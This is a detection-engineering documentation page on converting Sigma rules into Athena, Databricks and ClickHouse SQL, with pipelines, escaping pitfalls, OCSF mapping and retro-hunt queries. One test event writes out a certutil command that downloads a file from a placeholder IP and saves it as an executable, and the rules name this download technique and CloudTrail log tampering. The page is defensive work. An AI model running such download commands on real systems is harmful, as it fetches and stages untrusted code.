---
icon: database
title: SQL data lakes
description: Convert Sigma to Athena, Databricks and ClickHouse SQL, point it at the right table, and decide which hunts belong in the lake instead of the SIEM.
badges: ["Athena", "Databricks", "ClickHouse"]
---

> [!TIP] Do this
> Alert from the SIEM and retro-hunt in the lake. Set the table with a page pipeline, write case-insensitive regexes with an inline `(?i)` instead of `|i`, and don't trust a plain equality on ClickHouse to ignore case.

You'll probably end up with two places to search. Your SIEM holds the last 30 to 90 days of the sources that alert, indexed and expensive. The lake holds a year or more of logs as Parquet in S3 or as Delta tables, and bills by the byte scanned. It often includes high-volume sources you didn't send to the SIEM, such as DNS, VPC flow logs and raw endpoint detection and response (EDR) exports.

You should keep alerting in the SIEM, as it has the scheduler, the case queue and the suppression logic, and bring Sigma to your lake for the hunts that need history. When a new SigmaHQ rule appears for a technique you hadn't covered, your lake can tell you within minutes whether it would have fired last spring. pySigma has a backend for each of the three common engines, and their output differs in ways that matter more than the syntax suggests.

## One rule in three dialects

The rule below is SigmaHQ's [certutil download rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml). The two page pipelines only name the table, `security_lake.process_activity` for Athena and `edr.process_events` for ClickHouse, which stand in for wherever your process events live.

```sigma live targets="athena,databricks,clickhouse" [Certutil download]
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains:
      - 'urlcache '
      - 'verifyctl '
      - 'URL '
  selection_http:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
```
```yaml pipeline target="athena" focus="6-7"
name: Athena table
priority: 100
transformations:
  - id: athena_table
    type: set_state
    key: table_name
    val: security_lake.process_activity
```
```yaml pipeline target="clickhouse" focus="6-7"
name: ClickHouse table
priority: 100
transformations:
  - id: clickhouse_table
    type: set_state
    key: table
    val: edr.process_events
```
```json events
[
  {"_expect": true, "_note": "A loader fetches its second stage with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil.exe -urlcache -f http://198.51.100.20/a.txt a.exe"},
  {"_expect": false, "_note": "An administrator dumps a certificate to check its expiry", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil.exe -dump C:\\certs\\web.cer"}
]
```

Each backend chose a different way to honour Sigma's case-insensitive matching, and that choice decides what the query costs.

| Engine | `endswith` and `contains` | Plain equality | `\|re` |
|---|---|---|---|
| Athena | `LOWER(field) LIKE ... ESCAPE '\'` | `LOWER(field) = 'value'` | `REGEXP_LIKE`, drops the `i` flag |
| Databricks | `endswith(lower(field), ...)`, `contains(lower(field), ...)`, or `rlike '(?iu)...'` for lists | `lower(field) = 'value'` | `rlike` with `(?iu)` |
| ClickHouse | `ILIKE` | `field = 'Value'`, case-sensitive | `match()` with `(?i)` |

Athena and Databricks lower every column they compare, so the engine has to read and transform every row it filters. On a partitioned Parquet table that is fine, because the cost is in the bytes scanned and the `WHERE` clause does not change them. Partition pruning does. Every hunt in Athena should carry a date range on the partition column, and the converted query does not add one.

Databricks writes the condition alone, with no `SELECT` or `FROM`, so you can drop it into a hunting query of your own. The `dbsql` format adds the rule title as a comment above it.

## Case on ClickHouse

Password sprayers often try the built-in administrator account, and Windows logs event 4625 with `TargetUserName` spelled the way the client sent it. The rule below looks for those failures, and the ClickHouse tab lets you compare its `TargetUserName` condition with the other two.

```sigma live tutorial targets="clickhouse,athena,databricks" [Built-in administrator failures, broken]
title: Failed logons to the built-in administrator
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    TargetUserName: Administrator
  condition: selection
level: low
```
```json events
[
  {"_expect": true, "_note": "A spray tool types the name with a capital A", "EventID": 4625, "TargetUserName": "Administrator"},
  {"_expect": true, "_note": "Another tool sends it in lower case", "EventID": 4625, "TargetUserName": "administrator"},
  {"_expect": false, "_note": "A user mistypes their own password", "EventID": 4625, "TargetUserName": "alice"}
]
```

Both events match the Sigma rule, but ClickHouse writes `TargetUserName='Administrator'`, which misses the lower-case attempt. The [SQLite](/docs/sqlite) backend makes the same choice. Before reading on, try to change the rule so that all three engines ignore case.

The `|re|i` modifier looks like the answer, and it works on ClickHouse and Databricks, but Athena's backend drops the `i` flag and writes a case-sensitive `REGEXP_LIKE`. An inline `(?i)` inside the regex survives all three, and the `^` and `$` anchors keep it an exact match.

```sigma live targets="clickhouse,athena,databricks" focus="8" [Built-in administrator failures, fixed]
title: Failed logons to the built-in administrator
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    TargetUserName|re: '(?i)^administrator$'
  condition: selection
level: low
```
```json events
[
  {"_expect": true, "_note": "A spray tool types the name with a capital A", "EventID": 4625, "TargetUserName": "Administrator"},
  {"_expect": true, "_note": "Another tool sends it in lower case", "EventID": 4625, "TargetUserName": "administrator"},
  {"_expect": false, "_note": "A user mistypes their own password", "EventID": 4625, "TargetUserName": "alice"}
]
```

You'd waste your time rewriting every rule for ClickHouse. Most plain equalities in SigmaHQ compare values that a program writes in one fixed form, such as event IDs, `OriginalFileName` and CloudTrail `eventName`. You only need to rewrite the ones on names that people or attackers type, which means user names, host names and domains.

## Backslashes on Athena

Athena's backend writes every backslash twice. Inside `LIKE ... ESCAPE '\'` a pair means one backslash, so `endswith` and `contains` work. A plain string has no such escape, so `= 'c:\\windows\\system32\\svchost.exe'` asks for a path with doubled separators and `\\d` in a regex looks for a backslash followed by a `d`, and Athena raises no error for either.

Filters suffer most, because they name full paths. The one below should drop the Windows Time service. The pipeline splits the query at its quotes and turns each pair into a single backslash, except in a string that `ESCAPE` follows. Without it, each small clock correction comes back as an alert. The same file works with `sigma convert`.

```sigma live targets="athena" focus="9-10" [System time changed]
title: System time changed
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4616
  filter_main_time_service:
    ProcessName: 'C:\Windows\System32\svchost.exe'
    SubjectUserSid: S-1-5-19
  condition: selection and not 1 of filter_main_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "Someone sets the clock back from PowerShell", "EventID": 4616, "ProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "SubjectUserSid": "S-1-5-21-1004336348-1177238915-682003330-1104"},
  {"_expect": false, "_note": "The Windows Time service corrects a small drift", "EventID": 4616, "ProcessName": "C:\\Windows\\System32\\svchost.exe", "SubjectUserSid": "S-1-5-19"}
]
```
```yaml pipeline target="athena" focus="7-13"
name: Athena single backslashes
priority: 100
allowed_backends: [athena]
postprocessing:
  - id: single_backslashes
    type: template
    template: |-
      {%- set parts = query.split("'") -%}
      {%- for part in parts -%}
        {%- set like = (parts[loop.index] | default("")).startswith(" ESCAPE") -%}
        {{- part if like else part.replace("\\\\", "\\") -}}
        {{- "'" if not loop.last -}}
      {%- endfor -%}
```

Live blocks on other pages leave Athena out when its query has this problem. Athena also drops an event whose filter field is null, which [Field availability](/docs/field-availability#engine-behaviour-by-state) compares across engines.

## Security Lake tables

If your lake is Amazon Security Lake, the Athena backend ships an `athena_security_lake_table_name` pipeline that picks the table from the rule's log source. A CloudTrail rule goes to `amazon_security_lake_table_<region>_cloud_trail_mgmt_2_0`, with the region read from a pipeline variable, so the page pipeline below sets `backend_aws_table_region`.

That pipeline names the table and nothing else. Security Lake stores CloudTrail in the Open Cybersecurity Schema Framework (OCSF), with `eventName` in `api.operation` and `eventSource` in `api.service.name`. A CloudTrail rule converted with the table pipeline alone runs against columns that do not exist. The page pipeline adds that mapping.

```sigma live targets="athena@athena_security_lake_table_name" [CloudTrail logging stopped]
title: CloudTrail logging stopped
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: cloudtrail.amazonaws.com
    eventName:
      - StopLogging
      - DeleteTrail
  condition: selection
level: high
```
```yaml pipeline target="athena" focus="4-5,10-12"
name: CloudTrail in OCSF
priority: 100
vars:
  backend_aws_table_region: eu-west-1
transformations:
  - id: cloudtrail_to_ocsf
    type: field_name_mapping
    mapping:
      eventSource: api.service.name
      eventName: api.operation
      sourceIPAddress: src_endpoint.ip
```
```json events
[
  {"_expect": true, "_note": "An intruder stops the trail before acting", "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging"},
  {"_expect": false, "_note": "A pipeline reads the trail's status", "eventSource": "cloudtrail.amazonaws.com", "eventName": "GetTrailStatus"}
]
```

The test events keep CloudTrail's own names, because target pipelines don't apply to them. You can map only the fields the rules use and extend the list when a new rule fails, which the [strict mapping](/docs/data-quality/field-mapping#failing-on-unknown-fields) pattern turns into a CI error instead of a silent miss.

The converted predicate has no time bound, and Athena bills you for the bytes it scans. Security Lake's 2.0 tables are partitioned by `time_dt`, `region` and `accountid`, where the 1.0 tables used an `eventDay` string in `YYYYMMDD` form, according to AWS's [query examples for source version 2](https://docs.aws.amazon.com/security-lake/latest/userguide/subscriber-query-examples2.html). Wrap every scheduled query so it filters on `time_dt` and the accounts in scope before the Sigma predicate, and an hourly rule reads an hour of objects instead of the whole bucket. A `template` postprocessing step adds the bound to every rule you convert.

```yaml [time-bound.yml]
name: Last 75 minutes
priority: 100
postprocessing:
  - id: time_bound
    type: template
    template: |-
      SELECT * FROM ({{ query }}) WHERE time_dt > current_timestamp - INTERVAL '75' MINUTE
```

With the page pipeline above, the CloudTrail rule becomes `SELECT * FROM (SELECT * FROM amazon_security_lake_table_eu_west_1_cloud_trail_mgmt_2_0 WHERE ...) WHERE time_dt > ...`. The subquery keeps a rule's top-level `OR` from swallowing the time filter, which appending `AND time_dt > ...` to the query text would do. Run `EXPLAIN` on one converted query to confirm the scan stays inside the partitions you expect.

## Twenty SigmaHQ rules

Twenty SigmaHQ rules from the Windows, Linux and AWS folders were converted with each backend. ClickHouse 1.1.1 and Databricks 0.2.1 converted all twenty, and Athena 0.2.0 converted nineteen, refusing `aws_iam_backdoor_users_keys` because it does not support `fieldref` with `contains`. All three keep the Sysmon field names, though, so the conversion rate says only that the SQL is valid.

Most of your work goes into the columns. Each backend assumes one wide table with a column per Sigma field. Real lakes hold FDR exports with `event_simpleName`, OCSF with nested structs, or Sysmon XML flattened by whoever wrote the ingest job. The ClickHouse backend's `clickhouse_clicksiem` pipeline maps six Windows fields to one specific product's schema, so outside that product, you write a field mapping per table, one page pipeline each, and keep them in Git next to the table definitions.

## Retro-hunting with the converted predicate

You'll get the most out of a converted predicate inside a hand-written query that adds the date range and the grouping. The query below wraps the Databricks output of SigmaHQ's certutil rule, pasted unchanged into lines 4 to 6. It answers the question a hunt starts with, which hosts did this and when did they start.

```sql [retro-hunt.sql]
SELECT host, min(event_time) AS first_seen, max(event_time) AS last_seen, count(*) AS hits
FROM edr.process_events
WHERE event_date >= date_sub(current_date(), 365)
  AND (endswith(lower(Image), '\\certutil.exe') OR lower(OriginalFileName) = 'certutil.exe')
  AND (CommandLine rlike '(?iu).*(urlcache\\ |verifyctl\\ |URL\\ ).*')
  AND contains(lower(CommandLine), 'http')
GROUP BY host
ORDER BY first_seen
```

A short list with one early `first_seen` is an intrusion timeline. A long list where every host started on the same day is a software deployment, and the hosts belong in a [filter](/docs/filtering) before the rule goes to the SIEM.

## Scheduling in the lake

None of the three engines raises alerts the way a SIEM does, so you'll need a scheduler around each lake detection. The Databricks backend has a `lakewatch` output format and ClickHouse has `clickdetect`, which writes each rule as YAML with its query, level, group and an `active` flag.

For Athena, you can use EventBridge Scheduler to run the query on a timer and send non-empty results to the SIEM as a single event, so your case queue stays in one place. Whatever runs the query, you should give it a look-back longer than its interval. Objects reach S3 in batches, and a query that only reads the last hour misses files that arrive late.

## References

- [pySigma Athena backend on PyPI](https://pypi.org/project/pysigma-backend-athena/)
- [pySigma Databricks backend](https://github.com/alexott/pySigma-backend-databricks)
- [pySigma ClickHouse backend on PyPI](https://pypi.org/project/pysigma-backend-clickhouse/)
- [SigmaHQ: certutil download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [OCSF schema: API Activity](https://schema.ocsf.io/classes/api_activity)
- [AWS: Security Lake queries for source version 2 (OCSF 1.1.0)](https://docs.aws.amazon.com/security-lake/latest/userguide/subscriber-query-examples2.html)
- [AWS Cloud Operations: Optimize querying CloudTrail logs with partitioning in Athena](https://aws.amazon.com/blogs/mt/optimize-querying-aws-cloudtrail-logs-with-partitioning-in-amazon-athena)
- [ASD: Best practices for event logging and threat detection](https://www.cyber.gov.au/publication/best-practices-for-event-logging-and-threat-detection)
